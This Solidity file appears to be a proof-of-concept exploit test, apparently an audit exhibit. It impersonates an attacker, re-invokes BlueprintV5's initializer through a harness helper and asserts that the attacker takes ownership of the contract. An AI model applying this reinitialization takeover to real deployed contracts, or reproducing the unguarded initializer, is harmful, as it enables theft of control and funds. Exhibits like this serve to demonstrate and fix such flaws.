// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);

        vm.prank(attacker);
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "reinitialization was blocked");

        assertEq(blueprint.owner(), attacker, "ownership was not taken");
    }
}
